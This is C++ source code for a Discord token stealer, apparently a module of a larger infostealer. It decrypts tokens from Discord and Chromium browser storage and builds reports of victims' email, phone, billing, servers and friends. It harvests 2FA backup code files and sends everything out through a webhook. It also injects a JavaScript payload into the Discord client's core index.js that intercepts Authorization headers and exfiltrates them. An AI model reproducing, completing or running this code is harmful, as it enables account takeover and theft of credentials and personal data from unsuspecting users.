            {"orb_profile_badge",                  "\xF0\x9F\x94\xAE"},       // 🔮
            {"orbs_apprentice",                    "\xF0\x9F\x94\xAE"},       // 🔮
            {"orbs",                               "\xF0\x9F\x94\xAE"},       // 🔮
        };

        // Extract badges array with proper bracket depth
        size_t badges_start = profile.find("\"badges\"");
        std::string badges_raw;
        if (badges_start != std::string::npos) {
            size_t arr_start = profile.find("[", badges_start);
            if (arr_start != std::string::npos) {
                int depth = 0;
                size_t arr_end = arr_start;
                for (size_t i = arr_start; i < profile.size(); i++) {
                    if (profile[i] == '[') depth++;
                    else if (profile[i] == ']') { depth--; if (depth == 0) { arr_end = i; break; } }
                }
                badges_raw = profile.substr(arr_start, arr_end - arr_start + 1);
            }
        }

        std::cout << "[DEBUG] Badges array: " << badges_raw << std::endl;

        // Also log ALL badge IDs found for debugging
        {
            std::regex id_re(R"~~("id"\s*:\s*"([^"]+)")~~");
            auto it = std::sregex_iterator(badges_raw.begin(), badges_raw.end(), id_re);
            auto end = std::sregex_iterator();
            for (; it != end; ++it) {
                std::cout << "[DEBUG] Profile badge ID found: " << (*it)[1].str() << std::endl;
            }
        }

        for (auto& bm : bmap) {
            // Search with both "id":"value" and "id": "value" formats
            std::string needle1 = std::string("\"id\":\"") + bm.id + "\"";
            std::string needle2 = std::string("\"id\": \"") + bm.id + "\"";
            if (badges_raw.find(needle1) != std::string::npos ||
                badges_raw.find(needle2) != std::string::npos) {
                std::cout << "[DEBUG] Badge matched: " << bm.id << std::endl;
                add_badge(bm.emoji);
            }
        }
    } else {
        std::cout << "[DEBUG] Profile API returned no badges array" << std::endl;
    }

    // ── SOURCE 3: Always add Nitro badge from premium_type (use tenure-colored emoji)
    if (premium_type > 0) {
        // Use the tenure-colored emoji (orange for 1mo, etc.) not the generic gray one
        add_badge(nitro_emoji_duration);
    }

    std::cout << "[DEBUG] Final badges_str=" << badges_str << std::endl;

    // ── HQ Friends (Source: kynix.js concept)
    auto friends_raw = discord_api_get("/api/v9/users/@me/relationships", token);
    std::string hq_friends_str;
    int hq_friends_count = 0;
    if (!friends_raw.empty() && friends_raw.size() > 5) {
        size_t p = 0;
        while ((p = friends_raw.find("{", p)) != std::string::npos) {
            int depth = 0;
            size_t obj_end = p;
            for (size_t i = p; i < friends_raw.size(); i++) {
                if (friends_raw[i] == '{') depth++;
                else if (friends_raw[i] == '}') { depth--; if (depth == 0) { obj_end = i; break; } }
            }
            std::string obj = friends_raw.substr(p, obj_end - p + 1);
            std::string f_id    = json_str(obj, "id");
            std::string f_type  = json_str(obj, "type");
            std::string user_obj = json_str(obj, "user"); // This might be complex, simplified extraction:
            
            // Nested user object extraction
            size_t u_start = obj.find("\"user\":");
            if (u_start != std::string::npos) {
                std::string u_chunk = obj.substr(u_start);
                std::string f_name = json_str(u_chunk, "username");
                std::string f_disc = json_str(u_chunk, "discriminator");
                int64_t f_flags = 0;
                try { f_flags = std::stoll(json_str(u_chunk, "public_flags")); } catch (...) {}
                
                // HQ check: Staff, Partner, HypeSquad Events, Bug Hunter, Early Supporter, or Nitro (via flags if possible)
                // flags: 1(Staff), 2(Partner), 4(HS Events), 8(Bug Hunter 1), 512(Early Supporter), 16384(Bug Hunter 2)
                if (f_flags & (1|2|4|8|512|16384)) {
                    hq_friends_count++;
                    if (hq_friends_str.size() < 1000) {
                        hq_friends_str += "- " + f_name + (f_disc != "0" ? "#" + f_disc : "") + " (" + f_id + ")\n";
                    }
                }
            }
            p = obj_end + 1;
        }
    }
    if (hq_friends_str.empty()) hq_friends_str = "None\n";

    if (badges_str.empty()) badges_str = "None";
    else if (!badges_str.empty() && badges_str.back() == ' ') badges_str.pop_back();

    // ── Construct report
    std::stringstream ss;
    if (!disc.empty() && disc != "0")
        ss << "**" << uname << "#" << disc << "**";
    else
        ss << "**" << uname << "**";
    ss << " (`" << uid << "`)\n";

    ss << "<:email:1413229353843691680> Email: `" << (email.empty()||email=="null" ? "None" : email) << "`\n";
    ss << "<:phone:1413229602662252785> Phone: `" << (phone.empty()||phone=="null" ? "None" : phone) << "`\n";
    ss << "<:lockk:1413229832829014056> MFA: `" << mfa_detail << "`\n";
    ss << "<:world:1413221837676220446> Locale: `" << (locale.empty() ? "?" : locale) << "`\n";
    ss << "<:notebook:1413218184265338980> Created: `" << snowflake_to_date(uid) << "`\n";
    ss << "<:badgespremium:1413230008872210454> Nitro: " << nitro_str << "\n\n";

    ss << "<:cards:1413230537958625330> **Billing**:\n" << billing_str << "\n";

    ss << "<a:crown2:1413222572090331337> **Owned Servers (" << owned_guilds.size() << ")**:\n" << owned_str;
    if (owned_guilds.size() > 10) ss << "  ...+" << (owned_guilds.size()-10) << " more\n";
    ss << "\n";

    ss << "<:idcard:1413222293869432882> **Admin Servers (" << admin_guilds.size() << ")**:\n" << admin_str;
    if (admin_guilds.size() > 10) ss << "  ...+" << (admin_guilds.size()-10) << " more\n";
    ss << "\n";

    ss << "<:peoplestar:1413230802714411111> **HQ Friends (" << hq_friends_count << ")**:\n" << hq_friends_str << "\n";

    ss << "<:key:1413214568448266320> Token: `" << token << "`\n";
    ss << "─────────────────────\n";
    return ss.str();
}

// ─────────────────────────────────────────────
//  BACKUP CODE SCANNER
// ─────────────────────────────────────────────

void scan_backup_codes() {
    std::cout << "[*] Scanning for Discord backup codes..." << std::endl;
    
    char userprofile[MAX_PATH] = {};
    GetEnvironmentVariableA("USERPROFILE", userprofile, MAX_PATH);
    std::string profile = userprofile;

    std::vector<std::string> search_paths = {
        profile + "\\Desktop",
        profile + "\\Documents",
        profile + "\\Downloads"
    };

    std::vector<std::string> found_codes;
    std::regex code_regex(R"(discord_backup_codes|backup_codes|multi-factor-auth|2fa-backup-codes)");

    for (const auto& path : search_paths) {
        if (!std::filesystem::exists(path)) continue;
        try {
            for (const auto& entry : std::filesystem::directory_iterator(path)) {
                if (!entry.is_regular_file()) continue;
                std::string filename = entry.path().filename().string();
                if (std::regex_search(filename, code_regex) && entry.path().extension() == ".txt") {
                    std::ifstream f(entry.path(), std::ios::binary);
                    if (f) {
                        std::string content((std::istreambuf_iterator<char>(f)), {});
                        if (content.find("-") != std::string::npos && content.length() > 20) {
                            found_codes.push_back("**File:** `" + filename + "`\n```\n" + content + "\n```");
                        }
                    }
                }
            }
        } catch (...) {}
    }

    if (!found_codes.empty()) {
        std::stringstream ss;
        ss << "**[Discord Backup Codes]**\nFound " << found_codes.size() << " file(s):\n\n";
        for (const auto& code : found_codes) {
            ss << code << "\n---\n";
        }
        discord::send_message(ss.str(), "Discord_Data");
    }
}


// ─────────────────────────────────────────────
//  DISCORD INJECTION (Bypass / Persistence)
// ─────────────────────────────────────────────

void inject_discord() {
    std::cout << "[*] Attempting Discord injection..." << std::endl;

    char localappdata[MAX_PATH] = {};
    SHGetFolderPathA(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, localappdata);
    std::string sL = localappdata;

    std::vector<std::string> target_procs = {"Discord.exe", "DiscordCanary.exe", "DiscordPTB.exe"};
    std::vector<std::string> clients = {"Discord", "discordcanary", "discordptb"};

    // The injection payload (simplified version of kynix.js injection)
    // We escape backslashes and double quotes for C++ string literal
    std::string payload = "const fs = require('fs'), path = require('path'), https = require('https');\n"
                          "const webhook = '" + config::DISCORD_WEBHOOK_URL + "';\n"
                          "const index = module.exports = require('./core.asar');\n"
                          "const grab = async (token) => {\n"
                          "  if (!token) return;\n"
                          "  const data = JSON.stringify({content: '`' + require('os').hostname() + '` - **New Login/Token Intercepted**: `' + token + '`'});\n"
                          "  const url = new URL(webhook);\n"
                          "  const options = { hostname: url.hostname, path: url.pathname, method: 'POST', headers: {'Content-Type': 'application/json', 'Content-Length': data.length} };\n"
                          "  const req = https.request(options, (res) => {});\n"
                          "  req.on('error', (e) => {});\n"
                          "  req.write(data);\n"
                          "  req.end();\n"
                          "};\n"
                          "session.defaultSession.webRequest.onBeforeSendHeaders({ urls: ['https://discord.com/api/v*/users/@me*', 'https://*.discord.com/api/v*/users/@me*', 'https://discord.com/api/v*/auth/*'] }, (details, callback) => {\n"
                          "  if (details.requestHeaders['Authorization']) grab(details.requestHeaders['Authorization']);\n"
                          "  callback({ cancel: false, requestHeaders: details.requestHeaders });\n"
                          "});\n";

    for (const auto& client : clients) {
        std::string client_path = sL + "\\" + client;
        if (!std::filesystem::exists(client_path)) continue;

        try {
            for (const auto& entry : std::filesystem::directory_iterator(client_path)) {
                if (!entry.is_directory()) continue;
                std::string folder_name = entry.path().filename().string();
                if (folder_name.find("app-") == 0) {
                    std::string modules_path = entry.path().string() + "\\modules";
                    if (std::filesystem::exists(modules_path)) {
                        for (const auto& mod_entry : std::filesystem::directory_iterator(modules_path)) {
                            if (mod_entry.path().filename().string().find("discord_desktop_core") != std::string::npos) {
                                std::string index_path = mod_entry.path().string() + "\\discord_desktop_core\\index.js";
                                if (std::filesystem::exists(index_path)) {
                                    std::cout << "[*] Found target: " << index_path << std::endl;
                                    std::ofstream f(index_path, std::ios::trunc);
                                    if (f) {
                                        f << payload;
                                        f.close();
                                        std::cout << "[✓] Injected into " << client << std::endl;
                                    }
                                }
                            }
                        }
                    }
                }
            }
        } catch (...) {}
    }
}

// ─────────────────────────────────────────────
//  MAIN ENTRY POINT
// ─────────────────────────────────────────────

void steal_discord_tokens() {
    std::cout << "[*] Starting Discord Token Stealer & Capture..." << std::endl;
    DISCORD_LOG_VERBOSE("Verbose logging enabled - showing detailed scan information");

    char appdata[MAX_PATH]      = {};
    char localappdata[MAX_PATH] = {};
    SHGetFolderPathA(NULL, CSIDL_APPDATA,       NULL, 0, appdata);
    SHGetFolderPathA(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, localappdata);
    std::string sA = appdata, sL = localappdata;
    
    DISCORD_LOG_VERBOSE("APPDATA: " + sA);
    DISCORD_LOG_VERBOSE("LOCALAPPDATA: " + sL);

    std::set<std::string> found;

    // ── 1. Discord clients (Electron apps store tokens in Local Storage/leveldb)
    struct Client { std::string name, root; };
    std::vector<Client> clients = {
        {"Discord",        sA + "\\Discord"},
        {"Discord",        sL + "\\Discord"},  // Alternative LOCALAPPDATA path
        {"Discord Canary", sA + "\\discordcanary"},
        {"Discord Canary", sL + "\\discordcanary"},
        {"Discord PTB",    sA + "\\discordptb"},
        {"Discord PTB",    sL + "\\discordptb"},
        {"Discord PTB",    sA + "\\DiscordPTB"},  // Capitalized variant
        {"Discord PTB",    sL + "\\DiscordPTB"},
        {"Lightcord",      sA + "\\Lightcord"},
        {"ArmCord",        sA + "\\ArmCord"},
    };
    std::set<std::string> scanned_paths;
    int discord_clients_found = 0;
    int discord_clients_scanned = 0;
    
    DISCORD_LOG_VERBOSE("=== Discord Client Scan ===");
    for (auto& c : clients) {
        if (scanned_paths.find(c.root) != scanned_paths.end()) continue;
        scanned_paths.insert(c.root);
        
        if (!std::filesystem::exists(c.root)) {
            DISCORD_LOG_VERBOSE("  ✗ " + c.name + " path does not exist: " + c.root);
            continue;
        }
        
        discord_clients_found++;
        DISCORD_LOG_VERBOSE("  ✓ " + c.name + " found at: " + c.root);
        
        auto key = get_master_key(c.root);
        DISCORD_LOG_VERBOSE("    Master key size: " + std::to_string(key.size()) + " bytes");
        
        std::string leveldb_path = c.root + "\\Local Storage\\leveldb";
        if (std::filesystem::exists(leveldb_path)) {
            DISCORD_LOG_VERBOSE("    LevelDB path exists: " + leveldb_path);
            discord_clients_scanned++;
            std::cout << "[*] Scanning Discord client: " << c.name << std::endl;
            size_t before = found.size();
            scan_leveldb(leveldb_path, key, found);
            size_t after = found.size();
            DISCORD_LOG_VERBOSE("    Found " + std::to_string(after - before) + " token candidates");
        } else {
            DISCORD_LOG_VERBOSE("    ✗ LevelDB path does not exist: " + leveldb_path);
        }
    }
    DISCORD_LOG_VERBOSE("Discord clients found: " + std::to_string(discord_clients_found) + 
                       ", scanned: " + std::to_string(discord_clients_scanned));

    // ── 2. Chromium-based browsers (tokens stored encrypted in leveldb)
    struct Browser { std::string name, root; };
    std::vector<Browser> browsers = {
        {"Chrome",   sL + "\\Google\\Chrome\\User Data"},
        {"Edge",     sL + "\\Microsoft\\Edge\\User Data"},
        {"Brave",    sL + "\\BraveSoftware\\Brave-Browser\\User Data"},
        {"Yandex",   sL + "\\Yandex\\YandexBrowser\\User Data"},
        {"Opera",    sA + "\\Opera Software\\Opera Stable"},
        {"OperaGX",  sA + "\\Opera Software\\Opera GX Stable"},
        {"Vivaldi",  sL + "\\Vivaldi\\User Data"},
        {"Chromium", sL + "\\Chromium\\User Data"},
    };
    for (auto& b : browsers) {
        if (!std::filesystem::exists(b.root)) {
            std::cout << "[DEBUG] Browser root path does not exist: " << b.root << std::endl;
            continue;
        }
        std::cout << "[*] Scanning browser: " << b.name << " at " << b.root << std::endl;
        
        // Scan root-level leveldb (Opera/OperaGX) with root master key
        auto root_key = get_master_key(b.root);
        if (root_key.empty())
            std::cout << "[DEBUG] No root master key for " << b.name << std::endl;
        else
            std::cout << "[DEBUG] Root master key found for " << b.name << " (" << root_key.size() << " bytes)" << std::endl;
        
        std::string root_ldb = b.root + "\\Local Storage\\leveldb";
        if (std::filesystem::exists(root_ldb)) {
            std::cout << "[DEBUG] Scanning root leveldb: " << root_ldb << std::endl;
            scan_leveldb(root_ldb, root_key, found);
        }

        // Scan each profile subdirectory individually with its own Local State
        try {
            for (const auto& entry : std::filesystem::directory_iterator(b.root,
                    std::filesystem::directory_options::skip_permission_denied)) {
                if (!entry.is_directory()) continue;
                
                std::string profile_name = entry.path().filename().string();
                // Skip system folders
                if (profile_name == "SystemTemp" || profile_name == "Crashpad" || 
                    profile_name == "GrShaderCache" || profile_name == "ShaderCache" ||
                    profile_name == "MEIPreload" || profile_name == "SSLErrorAssistant" ||
                    profile_name == "Subresource Filter" || profile_name == "ZxcvbnData") {
                    continue;
                }
                
                std::cout << "[DEBUG] Scanning profile: " << profile_name << std::endl;
                
                // Get master key for this specific profile
                auto profile_key = get_master_key(entry.path().string());
                if (profile_key.empty()) {
                    // Fallback to root key if profile-specific key not found
                    profile_key = root_key;
                    std::cout << "[DEBUG] Using root key for profile " << profile_name << std::endl;
                } else {
                    std::cout << "[DEBUG] Profile-specific key found for " << profile_name 
                              << " (" << profile_key.size() << " bytes)" << std::endl;
                }
                
                std::string ldb = entry.path().string() + "\\Local Storage\\leveldb";
                if (std::filesystem::exists(ldb)) {
                    std::cout << "[DEBUG] Scanning profile leveldb: " << ldb << std::endl;
                    scan_leveldb(ldb, profile_key, found);
                } else {
                    std::cout << "[DEBUG] Profile leveldb does not exist: " << ldb << std::endl;
                }
            }
        } catch (const std::exception& e) {
            std::cout << "[DEBUG] Error scanning profiles for " << b.name << ": " << e.what() << std::endl;
        } catch (...) {
            std::cout << "[DEBUG] Unknown error scanning profiles for " << b.name << std::endl;
        }
    }

    std::cout << "[*] Discovery complete. Found " << found.size() << " candidate tokens." << std::endl;

    if (found.empty()) {
        std::cout << "[!] No Discord tokens found anywhere." << std::endl;
        return;
    }

    // ── 3. Validate & capture
    std::cout << "[*] Validating " << found.size() << " potential tokens..." << std::endl;
    std::set<std::string> seen_uids; // For deduplication
    int valid_count = 0;

    for (const auto& tok : found) {
        std::cout << "[DEBUG] Testing token: " << tok.substr(0, 10) << "..." << std::endl;
        
        // Quick verification of token by hitting the API
        std::string me = discord_api_get("/api/v10/users/@me", tok);
        if (me.find("\"id\"") != std::string::npos) {
            std::string uid = json_str(me, "id");
            
            // Check for duplicates
            if (seen_uids.find(uid) != seen_uids.end()) {
                std::cout << "[!] Duplicate account found (UID: " << uid << "). Skipping." << std::endl;
                continue;
            }
            
            seen_uids.insert(uid);
            
            // Capture full details
            std::string report_content = capture_details(tok);
            if (!report_content.empty()) {
                valid_count++;
                std::cout << "[✓] Valid token found! (UID: " << uid << ")" << std::endl;
                
                // Send EACH valid token as an individual report
                discord::send_message(report_content, "Discord_Tokens");
            }
        }
        
        if (valid_count >= 15) break;
    }

    if (valid_count == 0) {
        std::cout << "[!] Found " << found.size() << " candidates but none were valid or unique." << std::endl;
    } else {
        std::cout << "[✓] " << valid_count << " unique Discord account(s) reported individually." << std::endl;
    }

    // ─────────────────────────────────────────────
    //  PYTHON TOKEN FILE SCANNER (MatrixStealer.js'den adapte)
    // ─────────────────────────────────────────────
    std::cout << "[*] Scanning for Python token files (Browser-Datas)..." << std::endl;
    
    char cwd[MAX_PATH] = {};
    if (GetCurrentDirectoryA(MAX_PATH, cwd) == 0) {
        std::cout << "[!] Failed to get current directory." << std::endl;
        return;
    }

    std::string browser_datas_path = std::string(cwd) + "\\Browser-Datas";
    if (std::filesystem::exists(browser_datas_path)) {
        std::cout << "[*] Found Browser-Datas directory: " << browser_datas_path << std::endl;
        
        try {
            for (const auto& entry : std::filesystem::directory_iterator(browser_datas_path,
                    std::filesystem::directory_options::skip_permission_denied)) {
                if (!entry.is_regular_file()) continue;
                
                std::string filename = entry.path().filename().string();
                // *_tokens.txt dosyalarını ara (MatrixStealer.js'deki gibi)
                if (filename.size() > 11 && 
                    filename.substr(filename.size() - 11) == "_tokens.txt") {
                    std::string platform = filename.substr(0, filename.size() - 11);
                    std::cout << "[*] Found token file: " << filename << " (Platform: " << platform << ")" << std::endl;
                    
                    std::ifstream file(entry.path().string());
                    if (file) {
                        std::string line;
                        int line_count = 0;
                        int token_count = 0;
                        
                        while (std::getline(file, line)) {
                            line_count++;
                            // Trim whitespace
                            line.erase(0, line.find_first_not_of(" \t\r\n"));
                            line.erase(line.find_last_not_of(" \t\r\n") + 1);
                            
                            if (line.empty()) continue;
                            
                            // Basit token format kontrolü
                            if (line.size() >= 50 && 
                                (line.find('.') != std::string::npos || 
                                 line.substr(0, 4) == "mfa.")) {
                                // Token daha önce işlendi mi?
                                if (seen_uids.find(line) != seen_uids.end()) {
                                    std::cout << "[!] Token already processed from Python file, skipping." << std::endl;
                                    continue;
                                }
                                
                                // Token'ı doğrula
                                if (is_valid_token(line)) {
                                    token_count++;
                                    std::string uid = json_str(discord_api_get("/api/v10/users/@me", line), "id");
                                    if (uid.empty()) uid = "unknown";
                                    
                                    seen_uids.insert(line);
                                    std::string report_content = capture_details(line);
                                    if (!report_content.empty()) {
                                        valid_count++;
                                        std::cout << "[✓] Valid token from Python file! (UID: " << uid << ")" << std::endl;
                                        discord::send_message(report_content, "Discord_Tokens");
                                    }
                                }
                            }
                        }
                        std::cout << "[*] Processed " << line_count << " lines, found " << token_count << " valid tokens from " << filename << std::endl;
                    }
                }
            }
        } catch (const std::exception& e) {
            std::cout << "[!] Error scanning Python token files: " << e.what() << std::endl;
        }
    } else {
        std::cout << "[*] Browser-Datas directory not found at: " << browser_datas_path << std::endl;
    }
    
    std::cout << "[✓] Total " << valid_count << " Discord account(s) reported (including Python file tokens)." << std::endl;
}

} // namespace discord_stealer
